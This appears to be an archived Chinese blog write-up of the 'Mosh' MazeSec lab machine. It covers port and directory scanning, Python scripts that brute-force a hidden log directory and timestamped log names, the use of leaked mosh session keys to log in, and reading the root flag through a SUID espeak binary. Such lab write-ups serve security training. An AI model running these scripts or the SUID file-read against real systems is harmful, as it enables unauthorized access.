---
title: Mosh[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_Mosh
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 通过信息收集、目录爆破与日志时间戳预测，利用mosh远程连接获取用户权限，再借助espeak的SUID提权读取root flag。
license: 版权归原作者所有
content_hash: sha256:9c27e84b637997c3b0182ecb9ffe8782f3c7e48f77d718d7263a42187222e1f1
---

> **原文标题**：Mosh[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_Mosh>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

bash

```bash
1┌──(root㉿kali)-[~]
2└─# arp-scan -l | grep PCS
3192.168.31.121  08:00:27:87:61:61       PCS Systemtechnik GmbH
4
5┌──(root㉿kali)-[~]
6└─# IP=192.168.31.121
7
```

bash

```bash
1┌──(root㉿kali)-[~]
2└─# nmap -sV -sC -A $IP -Pn
3Starting Nmap 7.95 ( https://nmap.org ) at 2026-01-22 10:31 EST
4Nmap scan report for Mosh (192.168.31.121)
5Host is up (0.0040s latency).
6Not shown: 998 closed tcp ports (reset)
7PORT   STATE SERVICE VERSION
822/tcp open  ssh     OpenSSH 10.0 (protocol 2.0)
980/tcp open  http    nginx
10| http-robots.txt: 3 disallowed entries
11|_/admin/ /backup/ /*-logs/
12|_http-title: 403 Forbidden
13MAC Address: 08:00:27:87:61:61 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
14Device type: general purpose|router
15Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
16OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
17OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
18Network Distance: 1 hop
19
20TRACEROUTE
21HOP RTT     ADDRESS
221   4.01 ms Mosh (192.168.31.121)
23
24OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
25Nmap done: 1 IP address (1 host up) scanned in 8.69 seconds
```

# 目录扫描

bash

```bash
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.31.121
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              bak,zip,gz,php,txt,tar,shtml,php3,html,bk
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/.html                (Status: 403) [Size: 146]
19/robots.txt           (Status: 200) [Size: 70]
20/.html                (Status: 403) [Size: 146]
21Progress: 2426160 / 2426171 (100.00%)
22===============================================================
23Finished
24===============================================================
```

`robots.txt` 被扫出来了，但是 `robots.txt` 里面的 `/admin/` 和 `/backup/` 却没被扫出来，这俩是在字典里的

那么剩下的 `/*-logs/` 就很可疑了，爆破一下

python

```python
1import asyncio
2import aiohttp
3import string
4import itertools
5import time
6
7TARGET_IP = "192.168.31.121"
8BASE_URL = f"http://{TARGET_IP}/"
9SUFFIX = "-logs/"
10CONCURRENCY = 200
11
12# 数字 + 大小写字母
13CHARS = string.digits + string.ascii_letters
14
15async def check_url(session, semaphore, prefix):
16    """
17    异步检查单个 URL
18    """
19    url = f"{BASE_URL}{prefix}{SUFFIX}"
20
21    async with semaphore:
22        try:
23            # method="HEAD": 只取状态码
24            # allow_redirects=False: 不自动跳转
25            async with session.head(url, allow_redirects=False, timeout=3) as response:
26                if response.status != 404:
27                    print(f"\n[!] 发现目标: {url} => 状态码: {response.status}")
28                    return True
29        except Exception:
30            pass
31    return False
32
33async def main():
34    # 创建信号量
35    semaphore = asyncio.Semaphore(CONCURRENCY)
36
37    conn = aiohttp.TCPConnector(limit=0, ttl_dns_cache=300)
38    async with aiohttp.ClientSession(connector=conn, cookie_jar=aiohttp.DummyCookieJar()) as session:
39
40        # 0-6
41        for length in range(0, 7):
42            start_time = time.time()
43            total_combinations = len(CHARS) ** length if length > 0 else 1
44            print(f"[*] 正在测试长度: {length} 位 (组合数: {total_combinations})...")
45
46            tasks = []
47
48            # 0 位
49            if length == 0:
50                task = asyncio.create_task(check_url(session, semaphore, ""))
51                tasks.append(task)
52            else:
53                # 遍历所有组合
54                for p in itertools.product(CHARS, repeat=length):
55                    prefix = "".join(p)
56                    task = asyncio.create_task(check_url(session, semaphore, prefix))
57                    tasks.append(task)
58
59                    # 每生成 10000 个任务就等待一下
60                    if len(tasks) >= 10000:
61                        await asyncio.gather(*tasks)
62                        tasks = []
63
64            # 处理剩余的任务
65            if tasks:
66                await asyncio.gather(*tasks)
67
68            elapsed = time.time() - start_time
69            print(f"[*] 长度 {length} 位测试完成，耗时 {elapsed:.2f} 秒")
70
71if __name__ == "__main__":
72    try:
73        asyncio.run(main())
74    except KeyboardInterrupt:
75        print("\n[!] 用户停止扫描")
```

在输出中发现一个很合理的目标：

text

```
1[*] 正在测试长度: 0 位 (组合数: 1)...
2[*] 长度 0 位测试完成，耗时 0.00 秒
3[*] 正在测试长度: 1 位 (组合数: 62)...
4[*] 长度 1 位测试完成，耗时 0.06 秒
5[*] 正在测试长度: 2 位 (组合数: 3844)...
6[*] 长度 2 位测试完成，耗时 1.28 秒
7[*] 正在测试长度: 3 位 (组合数: 238328)...
8[*] 长度 3 位测试完成，耗时 87.64 秒
9[*] 正在测试长度: 4 位 (组合数: 14776336)...
10
11[!] 发现目标: http://192.168.31.121/mosh-logs/ => 状态码: 403
```

扫 `/mosh-logs/`

bash

```bash
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP/mosh-logs/ -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.31.121/mosh-logs/
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              php,php3,txt,html,bk,bak,tar,gz,zip,shtml
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/.html                (Status: 403) [Size: 146]
19/reminder             (Status: 200) [Size: 37]
20Progress: 458433 / 2426171 (18.90%)^C
21[!] Keyboard interrupt detected, terminating.
22Progress: 460189 / 2426171 (18.97%)
23===============================================================
24Finished
25===============================================================
```

发现 `reminder`，内容如下：

text

```
1$(date +\%Y-\%m-\%d_\%H-\%M-\%S).log
```

爆破日志

python

```python
1import requests
2from datetime import datetime, timedelta
3from concurrent.futures import ThreadPoolExecutor
4import sys
5
6TARGET_BASE = "http://192.168.31.121/mosh-logs"
7THREADS = 50
8TIMEOUT = 3
9MINUTES_BACK = 10     # 只查最近10分钟
10
11def generate_recent_logs():
12    now = datetime.now()
13    start = now - timedelta(minutes=MINUTES_BACK)
14    current = start
15    filenames = []
16    while current <= now:
17        filenames.append(current.strftime("%Y-%m-%d_%H-%M-%S.log"))
18        current += timedelta(seconds=1)
19    return filenames
20
21def check_log(filename):
22    url = f"{TARGET_BASE}/{filename}"
23    try:
24        resp = requests.get(url, timeout=TIMEOUT, stream=True)
25        if resp.status_code == 200:
26            content = resp.text.strip()
27            print(f"\n[+] HIT! {url}")
28            print(f"Content: {content}\n")
29            sys.exit(0)
30    except Exception:
31        pass
32
33def main():
34    logs = generate_recent_logs()
35    print(f"[*] Brute-forcing {len(logs)} log files from the last {MINUTES_BACK} minutes...")
36
37    with ThreadPoolExecutor(max_workers=THREADS) as executor:
38        executor.map(check_log, logs)
39
40if __name__ == "__main__":
41    main()
```

输出：

text

```
1[*] Brute-forcing 601 log files from the last 10 minutes...
2
3[+] HIT! http://192.168.31.121/mosh-logs/2026-01-23_00-13-00.log
4Content: MOSH CONNECT 60001 N6spYugHh+tc4+5CE+agKw
5
6mosh-server (mosh 1.4.0) [build mosh 1.4.0]
7Copyright 2012 Keith Winstein <mosh-devel@mit.edu>
8License GPLv3+: GNU GPL version 3 or later <http://gnu.org/licenses/gpl.html>.
9This is free software: you are free to change and redistribute it.
10There is NO WARRANTY, to the extent permitted by law.
11
12[mosh-server detached, pid = 2976]
13
14
15[+] HIT! http://192.168.31.121/mosh-logs/2026-01-23_00-14-00.log
16Content: Failed binding to 0.0.0.0:60001
17Error binding to any interface: bind: Address in use
18Network exception: bind: Address in use
19
20
21[+] HIT! http://192.168.31.121/mosh-logs/2026-01-23_00-15-00.log
22Content: MOSH CONNECT 60001 HkI8nACqMdJw2srrr/R7Fg
23
24mosh-server (mosh 1.4.0) [build mosh 1.4.0]
25Copyright 2012 Keith Winstein <mosh-devel@mit.edu>
26License GPLv3+: GNU GPL version 3 or later <http://gnu.org/licenses/gpl.html>.
27This is free software: you are free to change and redistribute it.
28There is NO WARRANTY, to the extent permitted by law.
29
30[mosh-server detached, pid = 2985]
31...
```

搜索发现 mosh 是一款基于 UDP 协议的远程终端软件，先获取最新的密钥，然后用 mosh 连接

bash

```bash
1┌──(root㉿kali)-[~]
2└─# MOSH_PORT=60001
3
4┌──(root㉿kali)-[~]
5└─# curl $IP/mosh-logs/2026-01-23_00-25-00.log
6MOSH CONNECT 60001 08FMHOhH7O2B61cxUQdtOQ
7
8mosh-server (mosh 1.4.0) [build mosh 1.4.0]
9Copyright 2012 Keith Winstein <mosh-devel@mit.edu>
10License GPLv3+: GNU GPL version 3 or later <http://gnu.org/licenses/gpl.html>.
11This is free software: you are free to change and redistribute it.
12There is NO WARRANTY, to the extent permitted by law.
13
14[mosh-server detached, pid = 3025]
15
16┌──(root㉿kali)-[~]
17└─# MOSH_KEY="08FMHOhH7O2B61cxUQdtOQ"
18
19┌──(root㉿kali)-[~]
20└─# MOSH_KEY="$MOSH_KEY" mosh-client "$IP" "$MOSH_PORT"
```

连上了

bash

```bash
1Mosh:~$ id
2uid=1000(mosh) gid=1000(mosh) groups=1000(mosh)
3Mosh:~$ pwd
4/home/mosh
5Mosh:~$ ls -ah
6.             ..            .ash_history  user.txt
7Mosh:~$ cat user.txt
8flag{user-3862995f666ac41681befb81b89a0103}
```

# 提权

检查 SUID

bash

```bash
1Mosh:~$ find / -perm -u=s -type f 2>/dev/null
2/bin/bbsuid
3/usr/bin/espeak
4Mosh:~$ ls -al /usr/bin/espeak
5-rwsr-sr-x    1 root     root         27048 Dec  7  2023 /usr/bin/espeak
```

[espeak | GTFOBins](https://gtfobins.org/gtfobins/espeak/) `espeak -qXf /root/root.txt`

text

```
1Unpronouncable? 'flag'
2 39     _) f (L01Y [f]
3
4Translate 'flag'
5  1     f        [f]
6 39     _) f (L01Y [f]
7
8  1     l        [l]
9
10  1     a        [a]
11
12  1     g        [g]
13
14Translate '{'
15
16Found: '_{' [lEftbreIs]
17Translate 'root'
18  1     r        [r]
19
20 36     oo       [u:]
21  1     o        [0]
22  4     X) o     [0#]
23
24  1     t        [t]
25
26Flags:  a   $nounf
27Translate 'a'
28 40     _) a (_D [,eI]
29  1     a        [a]
30 26     _) a (_  [a#]
31
32Found: '_9' [n'aIn]
33Found: 'e' [i:]
34Found: '_2X' [tw'Ent2i]
35Found: '_6' [s'Iks]
36Found: 'f' [Ef]
37Found: '_8X' ['eIti]
38Found: '_8' ['eIt]
39Flags:  a   $nounf
40Translate 'a'
41 40     _) a (_D [,eI]
42  1     a        [a]
43 26     _) a (_  [a#]
44 45     D_) a (_ [eI]
45
46Found: '_4X' [f'o@ti]
47Found: '_9' [n'aIn]
48Found: 'f' [Ef]
49Found: '_5X' [f'Ifti]
50Found: '_4' [f'o@]
51Translate 'ce'
52  1     c        [k]
53 22     c (e     [s]
54  1     e        [E]
55 45     XC) e (_N [i:]
56
57Found: '_3' [Tr'i:]
58Translate 'fe'
59  1     f        [f]
60
61  1     e        [E]
62 45     XC) e (_N [i:]
63
64Found: '_2X' [tw'Ent2i]
65Found: '_9' [n'aIn]
66Flags:  a   $nounf
67Translate 'a'
68 40     _) a (_D [,eI]
69  1     a        [a]
70 26     _) a (_  [a#]
71 45     D_) a (_ [eI]
72
73Found: '_8' ['eIt]
74Found: 'b' [bi:]
75Found: '_9' [n'aIn]
76Found: 'f' [Ef]
77Found: '_8' ['eIt]
78Found: 'f' [Ef]
79Found: '_0C' [h'Vndr@d]
80Found: '_0M1' [T'aUz@nd]
81Found: '_2X' [tw'Ent2i]
82Found: '_9' [n'aIn]
83Flags:  a   $nounf
84Translate 'a'
85 40     _) a (_D [,eI]
86  1     a        [a]
87 26     _) a (_  [a#]
88 45     D_) a (_ [eI]
89
90Found: '_8' ['eIt]
91Found: 'b' [bi:]
92Found: '_9' [n'aIn]
93Found: 'f' [Ef]
94Found: '_8' ['eIt]
95Found: 'f' [Ef]
96Found: '_0C' [h'Vndr@d]
97Found: '_0M1' [T'aUz@nd]
98Found: '_3' [Tr'i:]
99Found: '_1' [w'02n]
100Found: '_0and' [@n]
101Found: '_3X' [T'3:ti]
102Found: '_3' [Tr'i:]
103Translate '}'
104
105Found: '_}' [raItbreIs]
106 fl'ag_:_: r'u:t,eI n'aIn 'i: tw'Entis'Iks 'Ef 'eIti;'eIt 'eI f'o@tin'aIn 'Ef f'Iftif'o@ s'i: Tr'i: f'i: tw'Entin'aIn 'eI 'eIt b'i: n'aIn 'Ef 'eIt 'Ef Tr'i: T'aUz@nd w'0nh'Vndr@d@n T'3:tiTr'i:
```

flag

```
🚩flag{root-a9e26f88a49f54ce3fe29a8b9f8f3133}
```
